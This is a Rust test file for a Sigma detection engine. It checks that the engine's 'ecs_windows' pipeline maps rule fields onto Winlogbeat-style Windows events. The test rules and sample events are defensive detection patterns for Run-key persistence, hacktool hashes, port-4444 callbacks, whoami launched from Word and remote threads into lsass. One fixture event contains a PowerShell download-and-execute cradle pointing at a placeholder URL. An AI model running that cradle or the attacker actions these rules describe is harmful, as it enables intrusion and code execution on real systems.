//! Regression for the builtin `ecs_windows` pipeline against Winlogbeat-shaped events.
//!
//! The events mirror what the Winlogbeat sysmon, security, and powershell
//! ingest pipelines produce: fields they rename live under ECS paths, the
//! rest stay under `winlog.event_data`.

use rsigma_eval::event::JsonEvent;
use rsigma_eval::{Engine, parse_pipeline, resolve_builtin_pipeline};
use rsigma_parser::parse_sigma_yaml;
use serde_json::json;

const ECS_WINDOWS_PIPELINE: &str = include_str!("../pipelines/ecs_windows.yml");

fn matches(rule: &str, event: &serde_json::Value) -> bool {
    let pipeline = parse_pipeline(ECS_WINDOWS_PIPELINE).expect("parse ecs_windows pipeline");
    let collection = parse_sigma_yaml(rule).expect("parse rule");
    let mut engine = Engine::new();
    engine
        .add_collection_with_pipelines(&collection, std::slice::from_ref(&pipeline))
        .expect("compile with pipeline");
    !engine.evaluate(&JsonEvent::borrow(event)).is_empty()
}

fn matches_without_pipeline(rule: &str, event: &serde_json::Value) -> bool {
    let collection = parse_sigma_yaml(rule).expect("parse rule");
    let mut engine = Engine::new();
    engine.add_collection(&collection).expect("compile");
    !engine.evaluate(&JsonEvent::borrow(event)).is_empty()
}

#[test]
fn ecs_windows_builtin_matches_embedded_yaml() {
    let from_builtin = resolve_builtin_pipeline("ecs_windows")
        .expect("ecs_windows is a builtin")
        .expect("parse builtin ecs_windows");
    let from_file = parse_pipeline(ECS_WINDOWS_PIPELINE).expect("parse ecs_windows.yml");
    assert_eq!(from_builtin.name, from_file.name);
    assert_eq!(
        from_builtin.transformations.len(),
        from_file.transformations.len()
    );
}

#[test]
fn registry_details_maps_to_registry_data_strings() {
    let rule = r#"
title: Run key persistence
id: 00000000-0000-0000-0000-0000000000e1
logsource:
    product: windows
    category: registry_event
detection:
    selection:
        TargetObject|contains: '\CurrentVersion\Run\'
        Details|endswith: '\Public\evil.exe'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "13"},
        "winlog": {"channel": "Microsoft-Windows-Sysmon/Operational", "event_data": {"EventType": "SetValue"}},
        "registry": {
            "path": "HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
            "data": {"strings": ["C:\\Users\\Public\\evil.exe"], "type": "REG_SZ"}
        }
    });
    assert!(matches(rule, &event));
    assert!(!matches_without_pipeline(rule, &event));
}

#[test]
fn process_hashes_split_into_process_hash_fields() {
    let rule = r#"
title: Known hacktool
id: 00000000-0000-0000-0000-0000000000e9
logsource:
    product: windows
    category: process_creation
detection:
    selection:
        Hashes|contains:
            - 'SHA256=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
            - 'IMPHASH=0B6E2F4A7C3D5E8F9A1B2C3D4E5F6A7B'
    condition: selection
"#;
    let by_sha256 = json!({
        "event": {"code": "1"},
        "process": {
            "executable": "C:\\Users\\Public\\tool.exe",
            "hash": {"sha256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}
        }
    });
    assert!(matches(rule, &by_sha256));
    let by_imphash = json!({
        "event": {"code": "1"},
        "process": {"pe": {"imphash": "0b6e2f4a7c3d5e8f9a1b2c3d4e5f6a7b"}}
    });
    assert!(matches(rule, &by_imphash));
    let other = json!({
        "event": {"code": "1"},
        "process": {"hash": {"sha256": "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"}}
    });
    assert!(!matches(rule, &other));
}

#[test]
fn file_hashes_split_into_file_hash_fields() {
    let rule = r#"
title: Vulnerable driver
id: 00000000-0000-0000-0000-0000000000ea
logsource:
    product: windows
    category: driver_load
detection:
    selection:
        Hashes|contains:
            - 'MD5=0123456789ABCDEF0123456789ABCDEF'
            - 'IMPHASH=FEDCBA9876543210FEDCBA9876543210'
    condition: selection
"#;
    let by_md5 = json!({
        "event": {"code": "6"},
        "file": {"path": "C:\\Windows\\System32\\drivers\\vuln.sys", "hash": {"md5": "0123456789abcdef0123456789abcdef"}}
    });
    assert!(matches(rule, &by_md5));
    let by_imphash = json!({
        "event": {"code": "6"},
        "file": {"pe": {"imphash": "fedcba9876543210fedcba9876543210"}}
    });
    assert!(matches(rule, &by_imphash));
    assert!(!matches_without_pipeline(rule, &by_md5));
}

#[test]
fn bare_hash_algorithm_is_inferred_from_length() {
    let rule = r#"
title: Stream with known hash
id: 00000000-0000-0000-0000-0000000000eb
logsource:
    product: windows
    category: create_stream_hash
detection:
    selection:
        Hash: '0123456789abcdef0123456789abcdef01234567'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "15"},
        "file": {"path": "C:\\Users\\Public\\a.txt:Zone.Identifier", "hash": {"sha1": "0123456789abcdef0123456789abcdef01234567"}}
    });
    assert!(matches(rule, &event));
}

fn network_rule(initiated: &str) -> String {
    format!(
        r#"
title: Outbound connection
id: 00000000-0000-0000-0000-0000000000e2
logsource:
    product: windows
    category: network_connection
detection:
    selection:
        Initiated: {initiated}
        DestinationPort: 4444
    condition: selection
"#
    )
}

fn network_event(direction: &str) -> serde_json::Value {
    json!({
        "event": {"code": "3"},
        "network": {"direction": direction, "transport": "tcp"},
        "destination": {"ip": "203.0.113.7", "port": 4444},
        "process": {"executable": "C:\\Windows\\System32\\rundll32.exe"}
    })
}

#[test]
fn initiated_true_maps_to_egress() {
    for value in ["'true'", "'True'", "true"] {
        let rule = network_rule(value);
        assert!(
            matches(&rule, &network_event("egress")),
            "Initiated: {value} should match network.direction: egress"
        );
        assert!(
            !matches(&rule, &network_event("ingress")),
            "Initiated: {value} must not match network.direction: ingress"
        );
    }
}

#[test]
fn initiated_false_maps_to_ingress() {
    for value in ["'false'", "false"] {
        let rule = network_rule(value);
        assert!(matches(&rule, &network_event("ingress")));
        assert!(!matches(&rule, &network_event("egress")));
    }
}

#[test]
fn security_logon_fields_follow_winlogbeat() {
    let rule = r#"
title: Remote logon by admin
id: 00000000-0000-0000-0000-0000000000e3
logsource:
    product: windows
    service: security
detection:
    selection:
        EventID: 4624
        LogonType: 10
        TargetUserName: 'admin'
        IpAddress: '198.51.100.20'
        WorkstationName: 'ATTACKER-PC'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "4624"},
        "winlog": {
            "channel": "Security",
            "event_data": {"LogonType": "10", "TargetUserName": "admin", "SubjectUserName": "-"}
        },
        "source": {"ip": "198.51.100.20", "port": 50122, "domain": "ATTACKER-PC"}
    });
    assert!(matches(rule, &event));
    assert!(!matches_without_pipeline(rule, &event));
}

#[test]
fn security_placeholder_ip_stays_in_event_data() {
    let rule = r#"
title: Logon without source address
id: 00000000-0000-0000-0000-0000000000e4
logsource:
    product: windows
    service: security
detection:
    selection:
        EventID: 4625
        IpAddress: '-'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "4625"},
        "winlog": {"channel": "Security", "event_data": {"IpAddress": "-", "TargetUserName": "bob"}}
    });
    assert!(matches(rule, &event));
}

#[test]
fn security_process_creation_fields_follow_winlogbeat() {
    let rule = r#"
title: Shell spawned by Office
id: 00000000-0000-0000-0000-0000000000e5
logsource:
    product: windows
    service: security
detection:
    selection:
        EventID: 4688
        NewProcessName|endswith: '\cmd.exe'
        ParentProcessName|endswith: '\WINWORD.EXE'
        CommandLine|contains: 'whoami'
        SubjectUserName: 'alice'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "4688"},
        "winlog": {
            "channel": "Security",
            "event_data": {"CommandLine": "cmd.exe /c whoami", "SubjectUserName": "alice", "ProcessId": "0x1a4"}
        },
        "process": {
            "executable": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "cmd.exe /c whoami",
            "parent": {"executable": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}
        },
        "user": {"name": "alice"}
    });
    assert!(matches(rule, &event));
}

#[test]
fn powershell_script_block_and_path_follow_winlogbeat() {
    let rule = r#"
title: Encoded download cradle
id: 00000000-0000-0000-0000-0000000000e6
logsource:
    product: windows
    category: ps_script
detection:
    selection:
        ScriptBlockText|contains: 'DownloadString'
        Path|endswith: '\stage.ps1'
    condition: selection
"#;
    let event = json!({
        "event": {"code": "4104"},
        "winlog": {"channel": "Microsoft-Windows-PowerShell/Operational", "event_data": {"MessageNumber": "1"}},
        "powershell": {"file": {"script_block_text": "IEX (New-Object Net.WebClient).DownloadString('http://x')"}},
        "file": {"path": "C:\\Users\\Public\\stage.ps1"}
    });
    assert!(matches(rule, &event));
    assert!(!matches_without_pipeline(rule, &event));
}

#[test]
fn unmapped_fields_fall_back_to_event_data() {
    let rule = r#"
title: Remote thread into lsass
id: 00000000-0000-0000-0000-0000000000e7
logsource:
    product: windows
    category: create_remote_thread
detection:
    selection:
        SourceImage|endswith: '\rundll32.exe'
        TargetImage|endswith: '\lsass.exe'
        NewThreadId: 4242
    condition: selection
"#;
    let event = json!({
        "event": {"code": "8"},
        "winlog": {
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "event_data": {"TargetImage": "C:\\Windows\\System32\\lsass.exe", "NewThreadId": "4242"}
        },
        "process": {"executable": "C:\\Windows\\System32\\rundll32.exe"}
    });
    assert!(matches(rule, &event));
}

#[test]
fn already_dotted_fields_are_not_prefixed() {
    let rule = r#"
title: ECS-native rule
id: 00000000-0000-0000-0000-0000000000e8
logsource:
    product: windows
detection:
    selection:
        host.name: 'WS01'
        Channel: 'Security'
    condition: selection
"#;
    let event = json!({
        "host": {"name": "WS01"},
        "winlog": {"channel": "Security"}
    });
    assert!(matches(rule, &event));
}
